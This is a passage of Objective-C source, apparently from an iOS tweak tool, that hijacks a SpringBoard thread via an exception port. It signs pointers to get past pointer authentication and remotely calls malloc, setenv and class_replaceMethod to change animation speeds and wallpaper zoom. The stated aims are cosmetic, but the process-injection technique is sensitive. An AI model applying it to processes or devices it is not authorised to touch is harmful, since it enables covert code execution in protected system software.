    NSError **error, NSString *label) {
    const size_t spillBytes = 80;
    const uint8_t *source = bytes;
    size_t spills = (size + spillBytes - 1) / spillBytes;
    for (size_t index = 0; index < spills; ++index) {
        uint64_t data[10] = {0};
        size_t amount = size - index * spillBytes;
        if (amount > spillBytes) amount = spillBytes;
        memcpy(data, source + index * spillBytes, amount);
        uint64_t arguments[1] = {targetAddress + index * spillBytes};
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, setjmpFn, arguments, 1, data, 10,
                NULL, logger, error,
                [label stringByAppendingFormat:@"-%zu", index])) {
            return NO;
        }
    }
    return YES;
}

static BOOL RCDuoApplyAnimationSpeed(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoAnimSpeedOptions *options, void (^progress)(NSInteger),
    krw_log_block_t logger, NSError **error) {
    static const char *const kOpenKeys[] = {
        "homeGestureCenterRowZoomUpSettings",
        "homeGestureEdgeRowZoomUpSettings",
        "zoomUpSettings",
        "genieFullScreenCenterRowZoomUpSettings",
        "genieFullScreenEdgeRowZoomUpSettings",
        "genieWindowedZoomUpSettings",
        "centerZoomSettings",
        "launchAppFromSwitcherSettings",
        "iconFadeInSettings",
    };
    static const char *const kCloseKeys[] = {
        "homeGestureBottomRowZoomDownLayoutSettings",
        "homeGestureBottomRowZoomDownPositionSettings",
        "homeGestureBottomRowZoomDownScaleSettings",
        "homeGestureTopRowZoomDownLayoutSettings",
        "homeGestureTopRowZoomDownPositionSettings",
        "homeGestureTopRowZoomDownScaleSettings",
        "homeGestureSmallWidgetZoomDownLayoutSettings",
        "homeGestureSmallWidgetZoomDownPositionSettings",
        "homeGestureSmallWidgetZoomDownScaleSettings",
        "homeGestureMediumWidgetZoomDownLayoutSettings",
        "homeGestureMediumWidgetZoomDownPositionSettings",
        "homeGestureMediumWidgetZoomDownScaleSettings",
        "homeGestureLargeWidgetZoomDownLayoutSettings",
        "homeGestureLargeWidgetZoomDownPositionSettings",
        "homeGestureLargeWidgetZoomDownScaleSettings",
        "iconZoomDownSettings",
        "switcherToHomeSettings",
        "switcherZoomDownIconFadeOutSettings",
    };
    static const char *const kHomeSyncKeys[] = {
        "homeScreenScaleSettings",
        "homeScreenOpacitySettings",
        "wallpaperScaleSettings",
        "floatingDockIconFadeSettings",
    };
    if (!options) return NO;
    if (!options->enabled) {
        RCLog(logger, @"RC DUO ANIM_SPEED SKIP enabled=0");
        return YES;
    }

    double openSpeed = RCDuoClampAnimSpeed(options->openSpeed);
    double closeSpeed = RCDuoClampAnimSpeed(options->closeSpeed);
    double homeSpeed = (openSpeed + closeSpeed) * 0.5;
    BOOL syncHome = options->syncHome;

    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_getClass");
    if (!objcMsgSend || !mallocFn || !setjmpFn || !objcGetClassFn) {
        if (error) *error = RCError(171,
            @"animation speed remote call targets were unavailable");
        return NO;
    }

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t decimalClass = RCDuoClass(signer, "NSDecimalNumber");
    if (!stringClass || !decimalClass) {
        if (error) *error = RCError(172,
            @"animation speed Foundation classes were unavailable");
        return NO;
    }

    char blob[0x2000] = {0};
    size_t blobLen = 0;
    size_t offClassName = 0, offAnimSettingsKey = 0;
    size_t offOpenSpeed = 0, offCloseSpeed = 0, offHomeSpeed = 0;
    size_t offOpenKeys[sizeof(kOpenKeys) / sizeof(kOpenKeys[0])] = {0};
    size_t offCloseKeys[sizeof(kCloseKeys) / sizeof(kCloseKeys[0])] = {0};
    size_t offHomeKeys[sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0])] = {0};
#define RC_ANIM_APPEND(target, offsetVar, value) do { \
    size_t _len = strlen(value) + 1; \
    if (blobLen + _len > sizeof(blob)) { \
        if (error) *error = RCError(173, @"animation speed string table overflow"); \
        return NO; \
    } \
    (offsetVar) = blobLen; \
    memcpy(blob + blobLen, (value), _len); \
    blobLen += _len; \
} while (0)
    RC_ANIM_APPEND(blob, offClassName, "SBAppSwitcherDomain");
    RC_ANIM_APPEND(blob, offAnimSettingsKey, "animationSettings");
    char keyPath[160] = {0};
    for (size_t index = 0; index < sizeof(kOpenKeys) / sizeof(kOpenKeys[0]);
         ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response", kOpenKeys[index]);
        RC_ANIM_APPEND(blob, offOpenKeys[index], keyPath);
    }
    for (size_t index = 0; index < sizeof(kCloseKeys) / sizeof(kCloseKeys[0]);
         ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response", kCloseKeys[index]);
        RC_ANIM_APPEND(blob, offCloseKeys[index], keyPath);
    }
    for (size_t index = 0;
         index < sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0]); ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response",
                 kHomeSyncKeys[index]);
        RC_ANIM_APPEND(blob, offHomeKeys[index], keyPath);
    }
    char speedText[64] = {0};
    snprintf(speedText, sizeof(speedText), "%.17g", openSpeed);
    RC_ANIM_APPEND(blob, offOpenSpeed, speedText);
    snprintf(speedText, sizeof(speedText), "%.17g", closeSpeed);
    RC_ANIM_APPEND(blob, offCloseSpeed, speedText);
    snprintf(speedText, sizeof(speedText), "%.17g", homeSpeed);
    RC_ANIM_APPEND(blob, offHomeSpeed, speedText);
#undef RC_ANIM_APPEND

    uint64_t arguments[8] = {0};
    uint64_t result = 0;
    arguments[0] = 0x2000;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, arguments, 1, NULL, 0,
            &result, logger, error, @"anim-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(174,
            @"animation speed target buffer allocation failed");
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, blob, blobLen, logger,
            error, @"anim-spill")) return NO;
    if (progress) progress(1);

    uint64_t classArguments[1] = {buffer + offClassName};
    uint64_t domainClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, classArguments, 1,
            NULL, 0, &domainClass, logger, error, @"anim-class")) return NO;
    if (!domainClass) {
        if (error) *error = RCError(175,
            @"SBAppSwitcherDomain was unavailable in SpringBoard");
        return NO;
    }

    uint64_t animSettingsKey = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offAnimSettingsKey,
            0, 0, 0, &animSettingsKey, logger, error) ||
        !animSettingsKey) {
        if (error && !*error) *error = RCError(176,
            @"animationSettings key string creation failed");
        return NO;
    }
    uint64_t rootSettings = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, domainClass,
            "rootSettings", 0, 0, 0, 0, 0, &rootSettings, logger, error) ||
        !rootSettings) {
        if (error && !*error) *error = RCError(177,
            @"SBAppSwitcherDomain rootSettings was nil");
        return NO;
    }
    uint64_t animSettings = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, rootSettings,
            "valueForKey:", 1, animSettingsKey, 0, 0, 0, &animSettings,
            logger, error) ||
        !animSettings) {
        if (error && !*error) *error = RCError(178,
            @"SpringBoard animationSettings was nil");
        return NO;
    }

    uint64_t speedDecimals[3] = {0};
    size_t speedOffsets[3] = {offOpenSpeed, offCloseSpeed, offHomeSpeed};
    for (unsigned index = 0; index < 3; ++index) {
        uint64_t speedString = 0;
        if (!RCDuoRemoteMessage(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, stringClass,
                "stringWithUTF8String:", 1, buffer + speedOffsets[index],
                0, 0, 0, &speedString, logger, error) ||
            !speedString ||
            !RCDuoRemoteMessage(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, decimalClass,
                "decimalNumberWithString:", 1, speedString, 0, 0, 0,
                &speedDecimals[index], logger, error) ||
            !speedDecimals[index]) {
            if (error && !*error) *error = RCError(179,
                @"animation speed decimal creation failed");
            return NO;
        }
    }

    unsigned applied = 0, skipped = 0;
    for (unsigned group = 0; group < 3; ++group) {
        const char *const *keys = group == 0 ? kOpenKeys :
            group == 1 ? kCloseKeys : kHomeSyncKeys;
        const size_t *offsets = group == 0 ? offOpenKeys :
            group == 1 ? offCloseKeys : offHomeKeys;
        size_t count = group == 0 ?
            sizeof(kOpenKeys) / sizeof(kOpenKeys[0]) :
            group == 1 ? sizeof(kCloseKeys) / sizeof(kCloseKeys[0]) :
            sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0]);
        if (group == 2 && !syncHome) {
            skipped += (unsigned)count;
            continue;
        }
        uint64_t speedDecimal = speedDecimals[group];
        for (size_t index = 0; index < count; ++index) {
            uint64_t keyObject = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    stringClass, "stringWithUTF8String:", 1,
                    buffer + offsets[index], 0, 0, 0, &keyObject, logger,
                    error) || !keyObject) {
                if (error && !*error) *error = RCError(180,
                    [NSString stringWithFormat:
                        @"key string creation failed for %s",
                        keys[index]]);
                return NO;
            }
            uint64_t original = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    animSettings, "valueForKeyPath:", 1, keyObject, 0, 0, 0,
                    &original, logger, error)) return NO;
            if (!original) {
                ++skipped;
                continue;
            }
            uint64_t originalString = 0, originalDecimal = 0, divided = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    original, "stringValue", 0, 0, 0, 0, 0,
                    &originalString, logger, error) ||
                !originalString ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    decimalClass, "decimalNumberWithString:", 1,
                    originalString, 0, 0, 0, &originalDecimal, logger,
                    error) ||
                !originalDecimal ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    originalDecimal, "decimalNumberByDividingBy:", 1,
                    speedDecimal, 0, 0, 0, &divided, logger, error) ||
                !divided ||
                !RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    animSettings, "setValue:forKeyPath:", 2, divided,
                    keyObject, 0, 0, NULL, logger, error)) {
                if (error && !*error) *error = RCError(181,
                    [NSString stringWithFormat:
                        @"animation speed update failed for %s",
                        keys[index]]);
                return NO;
            }
            ++applied;
        }
    }
    if (progress) progress(2);
    RCLog(logger,
        @"RC DUO ANIM_SPEED PASS enabled=1 open=%.2f close=%.2f sync_home=%d applied=%u skipped=%u anim_settings=0x%016llx",
        openSpeed, closeSpeed, syncHome ? 1 : 0, applied, skipped,
        animSettings);
    if (progress) progress(3);
    return YES;
}

static BOOL RCDuoSetTargetEnvironment(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t mallocFn, uint64_t setjmpFn, const char *name,
    const char *value, krw_log_block_t logger, NSError **error) {
    uint64_t setenvFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setenv");
    if (!setenvFn) {
        if (error && !*error) *error = RCError(219,
            @"setenv is unavailable in the target");
        return NO;
    }

    size_t nameLength = strlen(name) + 1;
    size_t valueLength = strlen(value) + 1;
    uint64_t nameBuffer = 0;
    uint64_t valueBuffer = 0;
    uint64_t mallocArgs[1] = { nameLength };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &nameBuffer, logger, error, @"sb-env-name-buffer") || !nameBuffer) {
        return NO;
    }
    mallocArgs[0] = valueLength;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &valueBuffer, logger, error, @"sb-env-value-buffer") || !valueBuffer) {
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, nameBuffer, name, nameLength,
            logger, error, @"sb-env-name-write") ||
        !RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, valueBuffer, value, valueLength,
            logger, error, @"sb-env-value-write")) {
        return NO;
    }

    uint64_t setenvArgs[3] = { nameBuffer, valueBuffer, 1 };
    uint64_t setenvResult = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setenvFn, setenvArgs, 3, NULL, 0,
            &setenvResult, logger, error, @"sb-env-setenv") ||
        setenvResult != 0) {
        if (error && !*error) *error = RCError(219,
            @"failed to set SpringBoard environment");
        return NO;
    }
    RCLog(logger, @"RC DUO SB_DYLIB env=%@=%@", [NSString stringWithUTF8String:name],
          [NSString stringWithUTF8String:value]);
    return YES;
}

static NSString *RCDuoReadTargetCString(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t cString, krw_log_block_t logger) {
    if (!cString) return nil;
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t stringWithUTF8 = RCDuoSelector(
        signer, "stringWithUTF8String:");
    uint64_t lengthSelector = RCDuoSelector(signer, "length");
    uint64_t charSelector = RCDuoSelector(
        signer, "characterAtIndex:");
    if (!objcMsgSend || !stringClass || !stringWithUTF8 ||
        !lengthSelector || !charSelector) return nil;
    uint64_t string = 0;
    uint64_t stringArgs[3] = {stringClass, stringWithUTF8, cString};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, stringArgs, 3, NULL, 0,
            &string, logger, NULL, @"cc-dlerror-string") || !string) {
        return nil;
    }
    uint64_t length = 0;
    uint64_t lengthArgs[2] = {string, lengthSelector};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, lengthArgs, 2, NULL, 0,
            &length, logger, NULL, @"cc-dlerror-length") || length > 256) {
        length = length > 256 ? 256 : 0;
    }
    NSMutableString *result = [NSMutableString string];
    for (uint64_t index = 0; index < length; ++index) {
        uint64_t character = 0;
        uint64_t charArgs[3] = {string, charSelector, index};
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, charArgs, 3, NULL, 0,
                &character, logger, NULL, @"cc-dlerror-char")) {
            break;
        }
        [result appendFormat:@"%C", (unichar)character];
    }
    return result;
}

static BOOL RCDuoLoadAnimationDylib(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t mallocFn, uint64_t setjmpFn, NSString *dylibName,
    NSString *logTag, krw_log_block_t logger, NSError **error);

static BOOL RCDuoApplyWallpaperZoom(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoWallpaperZoomOptions *options, void (^progress)(NSInteger),
    krw_log_block_t logger, NSError **error) {
    if (!options) {
        if (error) *error = RCError(203,
            @"wallpaper zoom options were missing");
        return NO;
    }
    double zoomScale = options->enabled ? 1.2 : 1.0;

    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_getClass");
    if (!objcMsgSend || !mallocFn || !setjmpFn || !objcGetClassFn) {
        if (error) *error = RCError(204,
            @"wallpaper zoom remote call targets were unavailable");
        return NO;
    }
    uint64_t classGetInstanceMethodFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_getInstanceMethod");
    uint64_t methodGetImplementationFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "method_getImplementation");
    uint64_t methodGetTypeEncodingFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "method_getTypeEncoding");
    uint64_t classReplaceMethodFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_replaceMethod");
    uint64_t classGetSuperclassFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_getSuperclass");
    if (!classGetInstanceMethodFn || !methodGetImplementationFn ||
        !methodGetTypeEncodingFn || !classReplaceMethodFn ||
        !classGetSuperclassFn) {
        if (error) *error = RCError(211,
            @"wallpaper zoom Objective-C runtime helpers were unavailable");
        return NO;
    }

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t decimalClass = RCDuoClass(signer, "NSDecimalNumber");
    if (!stringClass || !decimalClass) {
        if (error) *error = RCError(205,
            @"wallpaper zoom Foundation classes were unavailable");
        return NO;
    }

    char blob[0x300] = {0};
    size_t blobLen = 0;
    size_t offClassName = 0, offAnimSettingsKey = 0;
    size_t offScaleKey = 0, offScaleText = 0;
    size_t offTargetClass = 0, offTargetClass2 = 0, offSourceClass = 0;
#define RC_ZOOM_APPEND(offsetVar, value) do { size_t _len = strlen(value) + 1; if (blobLen + _len > sizeof(blob)) { if (error) *error = RCError(206, @"wallpaper zoom string table overflow"); return NO; } (offsetVar) = blobLen; memcpy(blob + blobLen, (value), _len); blobLen += _len; } while (0)
    RC_ZOOM_APPEND(offClassName, "SBAppSwitcherDomain");
    RC_ZOOM_APPEND(offAnimSettingsKey, "animationSettings");
    RC_ZOOM_APPEND(offScaleKey, "wallpaperScaleInApplication");
    RC_ZOOM_APPEND(offTargetClass,
        "SBFullScreenToHomeIconZoomSwitcherModifier");
    RC_ZOOM_APPEND(offTargetClass2,
        "SBHomeScreenZoomSwitcherModifier");
    RC_ZOOM_APPEND(offSourceClass,
        "_SBFullScreenAppFloorSwitcherModifier");
    char scaleText[32] = {0};
    snprintf(scaleText, sizeof(scaleText), "%.3f", zoomScale);
    RC_ZOOM_APPEND(offScaleText, scaleText);
#undef RC_ZOOM_APPEND

    uint64_t arguments[1] = {sizeof(blob)};
    uint64_t result = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, arguments, 1, NULL, 0,
            &result, logger, error, @"wall-zoom-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(207,
            @"wallpaper zoom target buffer allocation failed");
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, blob, blobLen, logger,
            error, @"wall-zoom-spill")) return NO;
    if (progress) progress(1);

    uint64_t classArguments[1] = {buffer + offClassName};
    uint64_t domainClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, classArguments, 1,
            NULL, 0, &domainClass, logger, error, @"wall-zoom-class")) {
        return NO;
    }
    if (!domainClass) {
        if (error) *error = RCError(208,
            @"SBAppSwitcherDomain was unavailable in SpringBoard");
        return NO;
    }

#define RC_ZOOM_MSG(receiver_, selector_, count_, a1_, a2_, a3_, a4_, out_) RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, (receiver_), (selector_), (count_), (a1_), (a2_), (a3_), (a4_), (out_), logger, error)
    uint64_t animSettingsKey = 0, rootSettings = 0, animSettings = 0;
    uint64_t scaleKey = 0, scaleString = 0, scaleNumber = 0;
    if (!RC_ZOOM_MSG(stringClass, "stringWithUTF8String:", 1,
                     buffer + offAnimSettingsKey, 0, 0, 0,
                     &animSettingsKey) || !animSettingsKey) {
        if (error && !*error) *error = RCError(209,
            @"animationSettings key string creation failed");
        return NO;
    }
    if (!RC_ZOOM_MSG(domainClass, "rootSettings", 0, 0, 0, 0, 0,
                     &rootSettings) || !rootSettings) {
        if (error && !*error) *error = RCError(209,
            @"SBAppSwitcherDomain rootSettings was nil");
        return NO;
    }
    if (!RC_ZOOM_MSG(rootSettings, "valueForKey:", 1, animSettingsKey, 0, 0, 0,
                     &animSettings) || !animSettings) {
        if (error && !*error) *error = RCError(209,
            @"SpringBoard animationSettings was nil");
        return NO;
    }
    if (!RC_ZOOM_MSG(stringClass, "stringWithUTF8String:", 1,
                     buffer + offScaleKey, 0, 0, 0, &scaleKey) || !scaleKey) {
        if (error && !*error) *error = RCError(209,
            @"wallpaperScaleInApplication key string creation failed");
        return NO;
    }
    if (!RC_ZOOM_MSG(stringClass, "stringWithUTF8String:", 1,
                     buffer + offScaleText, 0, 0, 0, &scaleString) ||
        !scaleString) {
        if (error && !*error) *error = RCError(209,
            @"wallpaper zoom decimal string creation failed");
        return NO;
    }
    if (!RC_ZOOM_MSG(decimalClass, "decimalNumberWithString:", 1,
                     scaleString, 0, 0, 0, &scaleNumber) || !scaleNumber) {
        if (error && !*error) *error = RCError(209,
            @"wallpaper zoom decimal number creation failed");
        return NO;
    }
    if (progress) progress(2);
    if (!RC_ZOOM_MSG(animSettings, "setValue:forKey:", 2,
                     scaleNumber, scaleKey, 0, 0, NULL)) {
        if (error && !*error) *error = RCError(210,
            @"wallpaperScaleInApplication update failed");
        return NO;
    }

    uint64_t targetClassArgs[1] = {buffer + offTargetClass};
    uint64_t targetClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, targetClassArgs, 1,
            NULL, 0, &targetClass, logger, error,
            @"wall-zoom-target-class")) return NO;
    if (!targetClass) {
        if (error) *error = RCError(212,
            @"SBFullScreenToHomeIconZoomSwitcherModifier was unavailable in SpringBoard");
        return NO;
    }

    uint64_t targetClass2Args[1] = {buffer + offTargetClass2};
    uint64_t targetClass2 = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, targetClass2Args, 1,
            NULL, 0, &targetClass2, logger, error,
            @"wall-zoom-target-class2")) return NO;
    if (!targetClass2) {
        if (error) *error = RCError(217,
            @"SBHomeScreenZoomSwitcherModifier was unavailable in SpringBoard");
        return NO;
    }

    uint64_t sourceClassArgs[1] = {buffer + offSourceClass};
    uint64_t sourceClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, sourceClassArgs, 1,
            NULL, 0, &sourceClass, logger, error,
            @"wall-zoom-source-class")) return NO;

    uint64_t scaleSelector = RCDuoSelector(signer, "wallpaperScale");
    if (!scaleSelector) {
        if (error) *error = RCError(213,
            @"wallpaperScale selector translation failed");
        return NO;
    }

    uint64_t sourceMethod = 0;
    if (sourceClass) {
        uint64_t sourceMethodArgs[2] = {sourceClass, scaleSelector};
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, classGetInstanceMethodFn,
                sourceMethodArgs, 2, NULL, 0, &sourceMethod, logger, error,
                @"wall-zoom-source-method")) return NO;
    }
    if (!sourceMethod) {
        uint64_t superClassArgs[1] = {targetClass};
        uint64_t superClass = 0;
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, classGetSuperclassFn,
                superClassArgs, 1, NULL, 0, &superClass, logger, error,
                @"wall-zoom-superclass")) return NO;
        if (superClass) {
            uint64_t superMethodArgs[2] = {superClass, scaleSelector};
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    classGetInstanceMethodFn, superMethodArgs, 2, NULL, 0,
                    &sourceMethod, logger, error,
                    @"wall-zoom-super-method")) return NO;
        }
    }
    if (!sourceMethod) {
        if (error) *error = RCError(214,
            @"no wallpaperScale implementation was available to copy");
        return NO;
    }

    uint64_t methodArgs[1] = {sourceMethod};
    uint64_t sourceImp = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, methodGetImplementationFn, methodArgs, 1,
            NULL, 0, &sourceImp, logger, error,
            @"wall-zoom-source-imp") || !sourceImp) {
        if (error && !*error) *error = RCError(215,
            @"wallpaperScale source implementation was unavailable");
        return NO;
    }
    uint64_t sourceTypes = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, methodGetTypeEncodingFn, methodArgs, 1,
            NULL, 0, &sourceTypes, logger, error,
            @"wall-zoom-source-types") || !sourceTypes) {
        if (error && !*error) *error = RCError(215,
            @"wallpaperScale source type encoding was unavailable");
        return NO;
    }

    uint64_t replaceArgs[4] = {
        targetClass, scaleSelector, sourceImp, sourceTypes
    };
    uint64_t oldImp = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, classReplaceMethodFn, replaceArgs, 4,
            NULL, 0, &oldImp, logger, error,
            @"wall-zoom-replace-method")) return NO;

    uint64_t verifyMethod = 0;
    uint64_t verifyMethodArgs[2] = {targetClass, scaleSelector};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, classGetInstanceMethodFn,
            verifyMethodArgs, 2, NULL, 0, &verifyMethod, logger, error,
            @"wall-zoom-verify-method") || !verifyMethod) {
        if (error && !*error) *error = RCError(216,
            @"SBFullScreenToHomeIconZoomSwitcherModifier wallpaperScale is still missing");
        return NO;
    }
    uint64_t verifyArgs[1] = {verifyMethod};
    uint64_t verifyImp = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, methodGetImplementationFn, verifyArgs, 1,
            NULL, 0, &verifyImp, logger, error,
            @"wall-zoom-verify-imp") || verifyImp != sourceImp) {
        if (error && !*error) *error = RCError(216,
            @"SBFullScreenToHomeIconZoomSwitcherModifier wallpaperScale override did not take effect");
        return NO;
    }

    uint64_t replaceArgs2[4] = {
        targetClass2, scaleSelector, sourceImp, sourceTypes
    };
    uint64_t oldImp2 = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, classReplaceMethodFn, replaceArgs2, 4,
            NULL, 0, &oldImp2, logger, error,
            @"wall-zoom-replace-method2")) return NO;

    uint64_t verifyMethod2 = 0;
    uint64_t verifyMethod2Args[2] = {targetClass2, scaleSelector};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, classGetInstanceMethodFn,
            verifyMethod2Args, 2, NULL, 0, &verifyMethod2, logger, error,
            @"wall-zoom-verify-method2") || !verifyMethod2) {
        if (error && !*error) *error = RCError(218,
            @"SBHomeScreenZoomSwitcherModifier wallpaperScale is still missing");
        return NO;
    }
    uint64_t verifyArgs2[1] = {verifyMethod2};
    uint64_t verifyImp2 = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, methodGetImplementationFn, verifyArgs2, 1,
            NULL, 0, &verifyImp2, logger, error,
            @"wall-zoom-verify-imp2") || verifyImp2 != sourceImp) {
        if (error && !*error) *error = RCError(218,
            @"SBHomeScreenZoomSwitcherModifier wallpaperScale override did not take effect");
        return NO;
    }

    RCLog(logger,
        @"RC DUO WALLPAPER_ZOOM PASS enabled=%d scale=%.3f anim_settings=0x%016llx target_class=0x%016llx source_class=0x%016llx old_imp=0x%016llx new_imp=0x%016llx",
        options->enabled ? 1 : 0, zoomScale, animSettings, targetClass,
        sourceClass, oldImp, sourceImp);
    RCLog(logger,
        @"RC DUO WALLPAPER_ZOOM PASS2 enabled=%d scale=%.3f target_class=0x%016llx old_imp=0x%016llx new_imp=0x%016llx",
